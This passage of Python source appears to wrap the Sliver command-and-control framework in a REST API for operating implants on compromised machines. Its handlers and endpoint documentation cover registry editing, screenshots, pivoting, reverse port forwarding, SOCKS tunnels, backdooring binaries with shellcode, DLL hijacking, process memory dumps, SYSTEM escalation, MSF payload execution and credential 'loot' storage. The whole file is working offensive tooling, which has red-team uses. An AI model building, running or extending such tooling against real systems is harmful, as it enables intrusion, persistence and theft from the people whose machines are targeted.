    interactive = await _interact(iid, itype)
    req = sliver_pb2.GetPrivsReq()
    result = await interactive._stub.GetPrivs(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok(_pb(result))


@_api_handler
async def implant_current_token_owner(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    interactive = await _interact(iid, itype)
    req = sliver_pb2.CurrentTokenOwnerReq()
    result = await interactive._stub.CurrentTokenOwner(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok(_pb(result))


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT — ENVIRONMENT
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def implant_get_env(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    name = request.query.get("name", "")
    interactive = await _interact(iid, itype)
    result = await interactive.get_env(name)
    return _ok(_format_result(result))


@_api_handler
async def implant_set_env(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    result = await interactive.set_env(key=body["key"], value=body["value"])
    return _ok(_format_result(result))


@_api_handler
async def implant_unset_env(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    result = await interactive.unset_env(body["key"])
    return _ok(_format_result(result))


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT — SCREENSHOT
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def implant_screenshot(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    interactive = await _interact(iid, itype)
    result = await interactive.screenshot()
    return _ok(_format_result(result, {"Data": "b64"}))


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT — REGISTRY (WINDOWS)
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def implant_registry_read(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    result = await interactive.registry_read(
        hive=body["hive"], reg_path=body["reg_path"],
        key=body["key"], hostname=body.get("hostname", ""),
    )
    return _ok(_format_result(result))


@_api_handler
async def implant_registry_write(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    byte_value = base64.b64decode(body["byte_value_b64"]) if body.get("byte_value_b64") else b""
    result = await interactive.registry_write(
        hive=body["hive"], reg_path=body["reg_path"],
        key=body["key"], hostname=body.get("hostname", ""),
        string_value=body.get("string_value", ""),
        byte_value=byte_value,
        dword_value=body.get("dword_value", 0),
        qword_value=body.get("qword_value", 0),
        reg_type=body.get("reg_type", 1),
    )
    return _ok(_format_result(result))


@_api_handler
async def implant_registry_create_key(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    result = await interactive.registry_create_key(
        hive=body["hive"], reg_path=body["reg_path"],
        key=body["key"], hostname=body.get("hostname", ""),
    )
    return _ok(_format_result(result))


@_api_handler
async def implant_registry_delete_key(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    req = sliver_pb2.RegistryDeleteKeyReq(
        Hive=body["hive"], Path=body["reg_path"],
        Key=body["key"], Hostname=body.get("hostname", ""),
    )
    result = await interactive._stub.RegistryDeleteKey(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok(_pb(result))


@_api_handler
async def implant_registry_list_subkeys(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    req = sliver_pb2.RegistrySubKeyListReq(
        Hive=body["hive"], Path=body["reg_path"],
        Hostname=body.get("hostname", ""),
    )
    result = await interactive._stub.RegistryListSubKeys(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok(_pb(result))


@_api_handler
async def implant_registry_list_values(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    req = sliver_pb2.RegistryListValuesReq(
        Hive=body["hive"], Path=body["reg_path"],
        Hostname=body.get("hostname", ""),
    )
    result = await interactive._stub.RegistryListValues(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok(_pb(result))


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT — EXTENSIONS
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def implant_register_extension(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    req = sliver_pb2.RegisterExtensionReq(
        Name=body["name"], Data=base64.b64decode(body["data_b64"]),
        OS=body["os_target"], Init=body.get("init_func", ""),
    )
    result = await interactive._stub.RegisterExtension(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok(_pb(result))


@_api_handler
async def implant_call_extension(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    args_data = base64.b64decode(body["args_b64"]) if body.get("args_b64") else b""
    req = sliver_pb2.CallExtensionReq(
        Name=body["name"], Export=body["export"], Args=args_data,
    )
    result = await interactive._stub.CallExtension(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok(_format_result(result, {"Output": "b64"}))


@_api_handler
async def implant_list_extensions(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    interactive = await _interact(iid, itype)
    req = sliver_pb2.ListExtensionsReq()
    result = await interactive._stub.ListExtensions(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok(_pb(result))


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT — RECONFIGURE
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def implant_reconfigure(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    req = sliver_pb2.ReconfigureReq(
        ReconnectInterval=body.get("reconnect_interval", 0),
        BeaconInterval=body.get("beacon_interval", 0),
        BeaconJitter=body.get("beacon_jitter", 0),
    )
    result = await interactive._stub.Reconfigure(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok(_pb(result))


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT — PIVOTS
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def start_pivot_listener(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    type_map = {"tcp": 0, "udp": 1, "namedpipe": 2}
    pivot_type = body.get("pivot_type", 0)
    if isinstance(pivot_type, str):
        pivot_type = type_map.get(pivot_type.lower(), 0)
    req = sliver_pb2.PivotStartListenerReq(
        Type=pivot_type, BindAddress=body.get("bind_address", "0.0.0.0:9898"),
    )
    result = await interactive._stub.PivotStartListener(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok(_pb(result))


@_api_handler
async def stop_pivot_listener(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    req = sliver_pb2.PivotStopListenerReq(ID=body["pivot_id"])
    await interactive._stub.PivotStopListener(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok({"status": "stopped", "pivot_id": body["pivot_id"]})


@_api_handler
async def implant_pivot_listeners(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    interactive = await _interact(iid, itype)
    result = await interactive.pivot_listeners()
    return _ok([_pb(p) for p in result])


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT — REVERSE PORT FORWARDING
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def start_rport_fwd_listener(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    bind_address = body["bind_address"]
    forward_address = body["forward_address"]
    bind_port = body["bind_port"]
    forward_port = body["forward_port"]
    if ":" not in bind_address:
        bind_address = f"{bind_address}:{bind_port}"
    if ":" not in forward_address:
        forward_address = f"{forward_address}:{forward_port}"
    req = sliver_pb2.RportFwdStartListenerReq(
        BindAddress=bind_address, forwardAddress=forward_address,
        forwardPort=forward_port, BindPort=bind_port,
    )
    result = await interactive._stub.StartRportFwdListener(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok(_pb(result))


@_api_handler
async def list_rport_fwd_listeners(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    interactive = await _interact(iid, itype)
    req = sliver_pb2.RportFwdListenersReq()
    result = await interactive._stub.GetRportFwdListeners(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok(_pb(result))


@_api_handler
async def stop_rport_fwd_listener(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    req = sliver_pb2.RportFwdStopListenerReq(ID=body["listener_id"])
    result = await interactive._stub.StopRportFwdListener(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok(_pb(result))


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT — WIREGUARD SOCKS & PORT FORWARDING
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def wg_start_port_forward(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    await _require_wg(iid, itype)
    interactive = await _interact(iid, itype)
    req = sliver_pb2.WGPortForwardStartReq(
        LocalPort=body["local_port"], RemoteAddress=body["remote_address"],
    )
    result = await interactive._stub.WGStartPortForward(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok(_pb(result))


@_api_handler
async def wg_stop_port_forward(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    await _require_wg(iid, itype)
    interactive = await _interact(iid, itype)
    req = sliver_pb2.WGPortForwardStopReq(ID=body["forwarder_id"])
    result = await interactive._stub.WGStopPortForward(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok(_pb(result))


@_api_handler
async def wg_list_forwarders(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    await _require_wg(iid, itype)
    interactive = await _interact(iid, itype)
    req = sliver_pb2.WGTCPForwardersReq()
    result = await interactive._stub.WGListForwarders(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok(_pb(result))


@_api_handler
async def wg_start_socks(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    await _require_wg(iid, itype)
    interactive = await _interact(iid, itype)
    req = sliver_pb2.WGSocksStartReq(Port=body["port"])
    result = await interactive._stub.WGStartSocks(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok(_pb(result))


@_api_handler
async def wg_stop_socks(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    await _require_wg(iid, itype)
    interactive = await _interact(iid, itype)
    req = sliver_pb2.WGSocksStopReq(ID=body["socks_id"])
    result = await interactive._stub.WGStopSocks(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok(_pb(result))


@_api_handler
async def wg_list_socks_servers(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    await _require_wg(iid, itype)
    interactive = await _interact(iid, itype)
    req = sliver_pb2.WGSocksServersReq()
    result = await interactive._stub.WGListSocksServers(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok(_pb(result))


# ═══════════════════════════════════════════════════════════════════════
# SESSION-ONLY — SERVICES, BACKDOOR, SOCKS, DLL HIJACK
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def session_start_service(request):
    sid = request.match_info["id"]
    body = await _json_body(request)
    session = await _interact_session(sid)
    result = await session.start_service(
        name=body["name"], description=body["description"],
        exe=body["exe"], hostname=body.get("hostname", ""),
        arguments=body.get("arguments", ""),
    )
    return _ok(_pb(result))


@_api_handler
async def session_stop_service(request):
    sid = request.match_info["id"]
    body = await _json_body(request)
    session = await _interact_session(sid)
    result = await session.stop_service(
        name=body["name"], hostname=body.get("hostname", ""),
    )
    return _ok(_pb(result))


@_api_handler
async def session_remove_service(request):
    sid = request.match_info["id"]
    body = await _json_body(request)
    session = await _interact_session(sid)
    result = await session.remove_service(
        name=body["name"], hostname=body.get("hostname", ""),
    )
    return _ok(_pb(result))


@_api_handler
async def session_backdoor(request):
    sid = request.match_info["id"]
    body = await _json_body(request)
    session = await _interact_session(sid)
    result = await session.backdoor(
        remote_path=body["remote_path"], profile_name=body["profile_name"],
    )
    return _ok(_pb(result))


@_api_handler
async def create_socks_proxy(request):
    sid = request.match_info["id"]
    session = await _interact_session(sid)
    req = sliver_pb2.Socks(SessionID=session.session_id)
    result = await session._stub.CreateSocks(req, timeout=session.timeout)
    return _ok(_pb(result))


@_api_handler
async def close_socks_proxy(request):
    sid = request.match_info["id"]
    body = await _json_body(request)
    session = await _interact_session(sid)
    req = sliver_pb2.Socks(TunnelID=body["tunnel_id"], SessionID=session.session_id)
    await session._stub.CloseSocks(req, timeout=session.timeout)
    return _ok({"status": "closed", "tunnel_id": body["tunnel_id"]})


@_api_handler
async def implant_hijack_dll(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    ref_data = base64.b64decode(body["reference_dll_b64"]) if body.get("reference_dll_b64") else b""
    req = client_pb2.DllHijackReq(
        ReferenceDLLPath=body["reference_dll_path"],
        TargetLocation=body["target_path"],
        ProfileName=body["profile_name"],
        ReferenceDLL=ref_data,
    )
    result = await interactive._stub.HijackDLL(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok(_pb(result))


# ═══════════════════════════════════════════════════════════════════════
# INDEX & DOCS
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def index(request):
    routes = []
    for resource in request.app.router.resources():
        info = resource.get_info()
        path = info.get("path") or info.get("formatter", "")
        for route in resource:
            routes.append({"method": route.method, "path": path})
    routes.sort(key=lambda r: (r["path"], r["method"]))
    return _ok({
        "name": "Implant Operations REST API",
        "version": "1.0.0",
        "endpoints": len(routes),
        "docs": "/api/docs",
        "routes": routes,
    })


API_DOCS = {
    "name": "Implant Operations REST API",
    "version": "1.0.0",
    "description": "REST API for managing implant operations — sessions, beacons, listeners, file system, execution, privilege escalation, pivoting, and more.",
    "base_url": "http://{host}:{port}",
    "conventions": {
        "content_type": "application/json",
        "implant_type_param": "All implant-scoped endpoints (/api/implant/{id}/...) accept ?type=session|beacon (default: session)",
        "binary_data": "Binary payloads are base64-encoded in JSON fields suffixed _b64 (e.g. data_b64, assembly_b64)",
        "errors": "Errors return {\"error\": \"message\"} with appropriate HTTP status codes (400, 404, 500)",
        "beacon_tasks": "Beacon operations return {\"status\": \"task_queued\"} — poll GET /api/beacons/{id}/tasks for results",
    },
    "sections": [
        {
            "name": "Server",
            "endpoints": [
                {"method": "GET", "path": "/api/server/version", "description": "Server version info"},
                {"method": "GET", "path": "/api/server/operators", "description": "List connected operators"},
            ],
        },
        {
            "name": "Sessions",
            "endpoints": [
                {"method": "GET", "path": "/api/sessions", "description": "List all active sessions"},
                {"method": "GET", "path": "/api/sessions/{id}", "description": "Get session details"},
                {"method": "PUT", "path": "/api/sessions/{id}/name", "description": "Rename a session", "body": {"name": "string (required)"}},
                {"method": "DELETE", "path": "/api/sessions/{id}", "description": "Kill a session", "body": {"force": "bool (optional, default false)"}},
                {"method": "DELETE", "path": "/api/sessions/{id}/interactive", "description": "Close interactive session (revert to beacon)"},
            ],
        },
        {
            "name": "Session-Only Operations",
            "description": "These require a session ID (not beacon). Windows services return UNIMPLEMENTED on non-Windows targets.",
            "endpoints": [
                {"method": "POST", "path": "/api/sessions/{id}/services/start", "description": "Start a Windows service", "body": {"name": "string", "description": "string", "exe": "string", "hostname": "string (optional)", "arguments": "string (optional)"}},
                {"method": "POST", "path": "/api/sessions/{id}/services/stop", "description": "Stop a Windows service", "body": {"name": "string", "hostname": "string (optional)"}},
                {"method": "POST", "path": "/api/sessions/{id}/services/remove", "description": "Remove a Windows service", "body": {"name": "string", "hostname": "string (optional)"}},
                {"method": "POST", "path": "/api/sessions/{id}/backdoor", "description": "Backdoor a binary with shellcode", "body": {"remote_path": "string", "profile_name": "string"}},
                {"method": "POST", "path": "/api/sessions/{id}/socks/create", "description": "Create SOCKS5 proxy tunnel"},
                {"method": "POST", "path": "/api/sessions/{id}/socks/close", "description": "Close SOCKS5 proxy tunnel", "body": {"tunnel_id": "int"}},
            ],
        },
        {
            "name": "Beacons",
            "endpoints": [
                {"method": "GET", "path": "/api/beacons", "description": "List all beacons"},
                {"method": "GET", "path": "/api/beacons/{id}", "description": "Get beacon details"},
                {"method": "PUT", "path": "/api/beacons/{id}/name", "description": "Rename a beacon", "body": {"name": "string"}},
                {"method": "DELETE", "path": "/api/beacons/{id}", "description": "Kill a beacon"},
                {"method": "GET", "path": "/api/beacons/{id}/tasks", "description": "List beacon tasks"},
                {"method": "GET", "path": "/api/beacons/{id}/tasks/{task_id}", "description": "Get beacon task result"},
                {"method": "DELETE", "path": "/api/beacons/{id}/tasks/{task_id}", "description": "Cancel a pending beacon task"},
                {"method": "POST", "path": "/api/beacons/{id}/open-session", "description": "Upgrade beacon to interactive session", "body": {"delay": "int (optional, seconds)"}},
            ],
        },
        {
            "name": "Jobs",
            "endpoints": [
                {"method": "GET", "path": "/api/jobs", "description": "List active jobs (listeners, etc.)"},
                {"method": "GET", "path": "/api/jobs/{id}", "description": "Get job details"},
                {"method": "DELETE", "path": "/api/jobs/{id}", "description": "Kill a job"},
            ],
        },
        {
            "name": "Listeners",
            "endpoints": [
                {"method": "POST", "path": "/api/listeners/mtls", "description": "Start mTLS listener", "body": {"host": "string (default 0.0.0.0)", "port": "int (default 8888)", "persistent": "bool"}},
                {"method": "POST", "path": "/api/listeners/wg", "description": "Start WireGuard listener", "body": {"tun_ip": "string (required)", "port": "int", "n_port": "int", "key_port": "int"}},
                {"method": "POST", "path": "/api/listeners/dns", "description": "Start DNS listener", "body": {"domains": "list[string] (required)", "host": "string", "port": "int", "canaries": "bool", "enforce_otp": "bool"}},
                {"method": "POST", "path": "/api/listeners/http", "description": "Start HTTP listener", "body": {"host": "string", "port": "int (default 80)", "website": "string", "domain": "string"}},
                {"method": "POST", "path": "/api/listeners/https", "description": "Start HTTPS listener", "body": {"host": "string", "port": "int (default 443)", "website": "string", "domain": "string", "acme": "bool", "randomize_jarm": "bool"}},
                {"method": "POST", "path": "/api/listeners/stager/tcp", "description": "Start TCP stager", "body": {"host": "string", "port": "int", "data_b64": "string (base64 stage data)"}},
                {"method": "POST", "path": "/api/listeners/stager/http", "description": "Start HTTP stager", "body": {"host": "string", "port": "int", "data_b64": "string"}},
                {"method": "POST", "path": "/api/listeners/stager/https", "description": "Start HTTPS stager", "body": {"host": "string", "port": "int", "data_b64": "string", "acme": "bool"}},
            ],
        },
        {
            "name": "Implant Generation & Builds",
            "endpoints": [
                {"method": "POST", "path": "/api/implants/generate", "description": "Generate a new implant binary", "body": {"config": "object (ImplantConfig — GOOS, GOARCH, C2, Format, IsBeacon, etc.)"}},
                {"method": "POST", "path": "/api/implants/regenerate", "description": "Regenerate implant by name", "body": {"implant_name": "string"}},
                {"method": "GET", "path": "/api/implants/builds", "description": "List all implant builds"},
                {"method": "DELETE", "path": "/api/implants/builds/{name}", "description": "Delete an implant build"},
                {"method": "GET", "path": "/api/implants/canaries", "description": "List DNS canaries"},
            ],
        },
        {
            "name": "Profiles",
            "endpoints": [
                {"method": "GET", "path": "/api/profiles", "description": "List implant profiles"},
                {"method": "POST", "path": "/api/profiles", "description": "Save an implant profile", "body": {"Name": "string", "Config": "object (ImplantConfig)"}},
                {"method": "DELETE", "path": "/api/profiles/{name}", "description": "Delete a profile"},
            ],
        },
        {
            "name": "WireGuard (Server-Level)",
            "endpoints": [
                {"method": "GET", "path": "/api/wireguard/config", "description": "Generate WireGuard client config"},
                {"method": "GET", "path": "/api/wireguard/ip", "description": "Generate unique WireGuard IP"},
            ],
        },
        {
            "name": "Shellcode & Stagers",
            "endpoints": [
                {"method": "POST", "path": "/api/shellcode/msf-stager", "description": "Generate MSF stager", "body": {"arch": "string", "format": "string", "host": "string", "port": "int", "os_target": "string", "protocol": "TCP|HTTP|HTTPS"}},
                {"method": "POST", "path": "/api/shellcode/generate", "description": "Generate shellcode from PE/DLL", "body": {"data_b64": "string (base64 PE)", "function_name": "string", "arguments": "string (optional)"}},
                {"method": "GET", "path": "/api/shellcode/compiler", "description": "Get compiler capabilities"},
                {"method": "GET", "path": "/api/shellcode/encoders", "description": "List shellcode encoders"},
            ],
        },
        {
            "name": "Websites",
            "endpoints": [
                {"method": "GET", "path": "/api/websites", "description": "List all websites"},
                {"method": "GET", "path": "/api/websites/{name}", "description": "Get website details"},
                {"method": "DELETE", "path": "/api/websites/{name}", "description": "Remove a website"},
                {"method": "POST", "path": "/api/websites/{name}/content", "description": "Add content to website", "body": {"web_path": "string", "content_type": "string", "content_b64": "string"}},
                {"method": "PUT", "path": "/api/websites/{name}/content", "description": "Update website content", "body": {"web_path": "string", "content_type": "string", "content_b64": "string"}},
                {"method": "DELETE", "path": "/api/websites/{name}/content", "description": "Remove website content", "body": {"paths": "list[string]"}},
            ],
        },
        {
            "name": "Hosts & IOCs",
            "endpoints": [
                {"method": "GET", "path": "/api/hosts", "description": "List tracked hosts"},
                {"method": "GET", "path": "/api/hosts/{id}", "description": "Get host details with IOCs"},
                {"method": "DELETE", "path": "/api/hosts/{id}", "description": "Remove a host"},
                {"method": "DELETE", "path": "/api/hosts/{id}/iocs/{ioc_id}", "description": "Remove an IOC from a host"},
            ],
        },
        {
            "name": "Loot",
            "endpoints": [
                {"method": "GET", "path": "/api/loot", "description": "List all loot"},
                {"method": "POST", "path": "/api/loot", "description": "Add loot", "body": {"name": "string", "loot_type": "int (1=FILE, 2=CREDENTIAL)", "file_name": "string (optional)", "data_b64": "string (optional)"}},
                {"method": "DELETE", "path": "/api/loot/{id}", "description": "Remove loot"},
                {"method": "GET", "path": "/api/loot/{id}/content", "description": "Get loot content"},
            ],
        },
        {
            "name": "Monitoring",
            "endpoints": [
                {"method": "POST", "path": "/api/monitor/start", "description": "Start threat monitoring"},
                {"method": "POST", "path": "/api/monitor/stop", "description": "Stop monitoring"},
            ],
        },
        {
            "name": "Pivots (Server-Level)",
            "endpoints": [
                {"method": "GET", "path": "/api/pivots/graph", "description": "Get pivot connection topology"},
            ],
        },
        {
            "name": "Implant — File System",
            "description": "All endpoints: /api/implant/{id}/... with ?type=session|beacon",
            "endpoints": [
                {"method": "GET", "path": "/api/implant/{id}/ls", "description": "List directory", "query": {"path": "string (default .)"}},
                {"method": "POST", "path": "/api/implant/{id}/cd", "description": "Change directory", "body": {"path": "string"}},
                {"method": "GET", "path": "/api/implant/{id}/pwd", "description": "Print working directory"},
                {"method": "POST", "path": "/api/implant/{id}/mkdir", "description": "Create directory", "body": {"path": "string"}},
                {"method": "POST", "path": "/api/implant/{id}/rm", "description": "Remove file/dir", "body": {"path": "string", "recursive": "bool", "force": "bool"}},
                {"method": "POST", "path": "/api/implant/{id}/mv", "description": "Move/rename file", "body": {"src": "string", "dst": "string"}},
                {"method": "POST", "path": "/api/implant/{id}/download", "description": "Download file (returns base64)", "body": {"remote_path": "string", "recurse": "bool"}},
                {"method": "POST", "path": "/api/implant/{id}/upload", "description": "Upload file (auto-chunks large files)", "body": {"remote_path": "string", "data_b64": "string", "is_ioc": "bool", "overwrite": "bool", "chunk_size": "int (default 768KB)"}},
            ],
        },
        {
            "name": "Implant — Processes",
            "endpoints": [
                {"method": "GET", "path": "/api/implant/{id}/ps", "description": "List processes"},
                {"method": "POST", "path": "/api/implant/{id}/terminate", "description": "Kill a process", "body": {"pid": "int", "force": "bool"}},
                {"method": "POST", "path": "/api/implant/{id}/process-dump", "description": "Dump process memory (returns base64)", "body": {"pid": "int"}},
            ],
        },
        {
            "name": "Implant — Network",
            "endpoints": [
                {"method": "GET", "path": "/api/implant/{id}/ifconfig", "description": "Network interfaces"},
                {"method": "GET", "path": "/api/implant/{id}/netstat", "description": "Network connections", "query": {"tcp": "bool", "udp": "bool", "ipv4": "bool", "ipv6": "bool", "listening": "bool"}},
                {"method": "GET", "path": "/api/implant/{id}/ping", "description": "Round-trip ping via C2 channel"},
            ],
        },
        {
            "name": "Implant — Execution",
            "endpoints": [
                {"method": "POST", "path": "/api/implant/{id}/execute", "description": "Execute command", "body": {"exe": "string", "args": "list[string] or string", "output": "bool (default true)"}},
                {"method": "POST", "path": "/api/implant/{id}/execute-windows", "description": "Execute with Windows API (PPID spoofing, token)", "body": {"exe": "string", "args": "string", "output": "bool", "use_token": "bool", "ppid": "int"}},
                {"method": "POST", "path": "/api/implant/{id}/execute-shellcode", "description": "Inject shellcode in-memory", "body": {"data_b64": "string", "rwx": "bool", "pid": "int", "encoder": "string"}},
                {"method": "POST", "path": "/api/implant/{id}/execute-assembly", "description": "Execute .NET assembly in-memory", "body": {"assembly_b64": "string", "arguments": "string", "process": "string", "is_dll": "bool", "arch": "string", "class_name": "string", "method": "string"}},
                {"method": "POST", "path": "/api/implant/{id}/sideload", "description": "Sideload shared library", "body": {"data_b64": "string", "process_name": "string", "arguments": "string", "entry_point": "string", "kill": "bool"}},
                {"method": "POST", "path": "/api/implant/{id}/spawn-dll", "description": "Spawn DLL from memory (Windows)", "body": {"data_b64": "string", "process_name": "string", "arguments": "string", "entry_point": "string", "kill": "bool"}},
                {"method": "POST", "path": "/api/implant/{id}/msf", "description": "Execute MSF payload", "body": {"payload": "string", "lhost": "string", "lport": "int", "encoder": "string", "iterations": "int"}},
                {"method": "POST", "path": "/api/implant/{id}/msf-remote", "description": "Execute MSF payload in remote process", "body": {"payload": "string", "lhost": "string", "lport": "int", "pid": "int", "encoder": "string"}},
                {"method": "POST", "path": "/api/implant/{id}/migrate", "description": "Migrate to another process (Windows)", "body": {"pid": "int", "config": "object (ImplantConfig)"}},
                {"method": "POST", "path": "/api/implant/{id}/run-as", "description": "Run command as another user", "body": {"username": "string", "process_name": "string", "args": "string"}},
                {"method": "POST", "path": "/api/implant/{id}/ssh", "description": "Run SSH command through implant", "body": {"hostname": "string", "port": "int", "command": "string", "username": "string", "password": "string (optional)", "priv_key_b64": "string (optional)"}},
            ],
        },
        {
            "name": "Implant — Privileges (Windows)",
            "endpoints": [
                {"method": "POST", "path": "/api/implant/{id}/impersonate", "description": "Impersonate user token", "body": {"username": "string"}},
                {"method": "POST", "path": "/api/implant/{id}/revert-to-self", "description": "Revert from impersonation"},
                {"method": "POST", "path": "/api/implant/{id}/make-token", "description": "Create logon token", "body": {"username": "string", "password": "string", "domain": "string (optional)"}},
                {"method": "POST", "path": "/api/implant/{id}/get-system", "description": "Escalate to SYSTEM", "body": {"hosting_process": "string", "config": "object (ImplantConfig)"}},
                {"method": "GET", "path": "/api/implant/{id}/privs", "description": "List current token privileges"},
                {"method": "GET", "path": "/api/implant/{id}/token-owner", "description": "Get current token owner"},
            ],
        },
        {
            "name": "Implant — Environment",
            "endpoints": [
                {"method": "GET", "path": "/api/implant/{id}/env", "description": "Get environment variables", "query": {"name": "string (optional, empty=all)"}},
                {"method": "POST", "path": "/api/implant/{id}/env", "description": "Set environment variable", "body": {"key": "string", "value": "string"}},
                {"method": "DELETE", "path": "/api/implant/{id}/env", "description": "Unset environment variable", "body": {"key": "string"}},
            ],
        },
        {
            "name": "Implant — Screenshot",
            "endpoints": [
                {"method": "GET", "path": "/api/implant/{id}/screenshot", "description": "Capture screen (returns base64 PNG)"},
            ],
        },
        {
            "name": "Implant — Registry (Windows)",
            "endpoints": [
                {"method": "POST", "path": "/api/implant/{id}/registry/read", "description": "Read registry value", "body": {"hive": "string (HKCU, HKLM, ...)", "reg_path": "string", "key": "string", "hostname": "string (optional)"}},
                {"method": "POST", "path": "/api/implant/{id}/registry/write", "description": "Write registry value", "body": {"hive": "string", "reg_path": "string", "key": "string", "string_value": "string", "dword_value": "int", "reg_type": "int (1=SZ, 3=BINARY, 4=DWORD, 11=QWORD)"}},
                {"method": "POST", "path": "/api/implant/{id}/registry/create-key", "description": "Create registry key", "body": {"hive": "string", "reg_path": "string", "key": "string"}},
                {"method": "POST", "path": "/api/implant/{id}/registry/delete-key", "description": "Delete registry key", "body": {"hive": "string", "reg_path": "string", "key": "string"}},
                {"method": "POST", "path": "/api/implant/{id}/registry/subkeys", "description": "List registry subkeys", "body": {"hive": "string", "reg_path": "string"}},
                {"method": "POST", "path": "/api/implant/{id}/registry/values", "description": "List registry values", "body": {"hive": "string", "reg_path": "string"}},
            ],
        },
        {
            "name": "Implant — Extensions (BOF/COFF)",
            "endpoints": [
                {"method": "POST", "path": "/api/implant/{id}/extensions/register", "description": "Register extension", "body": {"name": "string", "data_b64": "string", "os_target": "string", "init_func": "string (optional)"}},
                {"method": "POST", "path": "/api/implant/{id}/extensions/call", "description": "Call extension function", "body": {"name": "string", "export": "string", "args_b64": "string (optional)"}},
                {"method": "GET", "path": "/api/implant/{id}/extensions", "description": "List registered extensions"},
            ],
        },
        {
            "name": "Implant — Reconfigure",
            "endpoints": [
                {"method": "POST", "path": "/api/implant/{id}/reconfigure", "description": "Change connection parameters", "body": {"reconnect_interval": "int (seconds)", "beacon_interval": "int (seconds)", "beacon_jitter": "int (seconds)"}},
            ],
        },
        {
            "name": "Implant — Pivots",
            "endpoints": [
                {"method": "POST", "path": "/api/implant/{id}/pivot/start", "description": "Start pivot listener", "body": {"pivot_type": "int or string (tcp/udp/namedpipe)", "bind_address": "string (default 0.0.0.0:9898)"}},
                {"method": "POST", "path": "/api/implant/{id}/pivot/stop", "description": "Stop pivot listener", "body": {"pivot_id": "int"}},
                {"method": "GET", "path": "/api/implant/{id}/pivot/listeners", "description": "List pivot listeners"},
            ],
        },
        {
            "name": "Implant — Reverse Port Forwarding",
            "endpoints": [
                {"method": "POST", "path": "/api/implant/{id}/rportfwd/start", "description": "Start reverse port forward", "body": {"bind_address": "string", "bind_port": "int", "forward_address": "string", "forward_port": "int"}},
